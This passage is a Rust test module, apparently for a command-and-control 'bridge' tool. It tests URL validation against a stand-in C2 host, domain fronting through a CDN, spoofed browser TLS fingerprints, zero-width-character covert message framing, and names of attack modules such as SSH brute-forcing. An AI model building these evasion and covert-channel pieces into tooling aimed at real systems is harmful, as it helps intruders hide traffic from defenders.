        assert!(validate_bridge_url("http://c2.example.com/api", true).is_err()); // audit-allow: test
        assert!(validate_bridge_url("http://c2.example.com/api", false).is_ok()); // audit-allow: test
        assert!(validate_bridge_url("https://user:pass@c2.example.com/api", true).is_err()); // audit-allow: test
        assert!(validate_bridge_url("file:///etc/passwd", false).is_err()); // audit-allow: test
    }

    #[test]
    fn domain_front_builds_url() {
        let df = DomainFront {
            front_domain: "cdn.cloudflare.com".into(),
            backend_host: "c2.example.com".into(),
            path_prefix: "/api".into(),
        };
        let url = df.build_url("/heartbeat");
        assert!(url.contains("cdn.cloudflare.com")); // audit-allow: test
        assert!(url.contains("/api/heartbeat")); // audit-allow: test
    }

    #[test]
    fn domain_front_known_fronts_not_empty() {
        let fronts = DomainFront::known_fronts();
        assert!(!fronts.is_empty()); // audit-allow: test
        assert!(fronts.contains(&"cloudflare.com")); // audit-allow: test
    }

    #[test]
    fn tls_fingerprint_random_is_valid() {
        let fp = TlsFingerprint::random_browser();
        assert!(fp.tls_version >= 0x300); // audit-allow: test
        assert!(!fp.label.is_empty()); // audit-allow: test
    }

    #[test]
    fn tls_fingerprint_summary() {
        let fp = TlsFingerprint::random_browser();
        let summary = fp.summary();
        assert!(summary.starts_with("TLS")); // audit-allow: test
        assert!(summary.contains('-')); // audit-allow: test
    }

    #[test]
    fn zw_encode_decode_roundtrip() {
        let payload = b"arcticfox bridge test payload";
        let encoded = ZwFrame::encode(0x42, 12345, payload);
        // Encoded should contain zero-width markers.
        assert!(encoded.contains('\u{200D}')); // audit-allow: test
        assert!(encoded.contains('\u{200C}')); // audit-allow: test

        let frame = ZwFrame::decode(&encoded).expect("ZW decode should succeed"); // audit-allow: test
        assert_eq!(frame.msg_type, 0x42); // audit-allow: test
        assert_eq!(frame.seq, 12345); // audit-allow: test
        assert_eq!(frame.payload, payload); // audit-allow: test
    }

    #[test]
    fn zw_decode_empty_input() {
        assert!(ZwFrame::decode("").is_none()); // audit-allow: test
        assert!(ZwFrame::decode("no markers here").is_none()); // audit-allow: test
    }

    #[test]
    fn zw_decode_truncated() {
        // Just markers, no payload
        let truncated = "\u{200D}\u{200C}";
        assert!(ZwFrame::decode(truncated).is_none()); // audit-allow: test
    }

    #[test]
    fn module_name_translation_known() {
        assert_eq!(translate_module_name("ssh_bruteforce"), "ssh_bruteforce"); // audit-allow: test
        assert_eq!(translate_module_name("port_scanner"), "portscan"); // audit-allow: test
        assert_eq!(translate_module_name("ssl_scanner"), "tls_scan"); // audit-allow: test
        assert_eq!(translate_module_name("wp_user_enum_rest"), "wp_user_enum"); // audit-allow: test
    }

    #[test]
    fn module_name_translation_unknown_fallback() {
        let result = translate_module_name("some-unknown-module");
        assert_eq!(result, "some_unknown_module"); // audit-allow: test
    }

    #[test]
    fn zw_bits2_mapping_is_bijective() {
        // Every valid 2-bit value (0-3) maps to a unique ZW char and back.
        for bits in 0u8..4 {
            let c = ZwFrame::bits2_to_zw(bits);
            let decoded = ZwFrame::zw_to_bits2(c);
            assert_eq!(decoded, Some(bits)); // audit-allow: test
        }
    }

    #[test]
    fn zw_invalid_char_returns_none() {
        assert_eq!(ZwFrame::zw_to_bits2('A'), None); // audit-allow: test
        assert_eq!(ZwFrame::zw_to_bits2(' '), None); // audit-allow: test
        assert_eq!(ZwFrame::zw_to_bits2('\0'), None); // audit-allow: test
    }
}
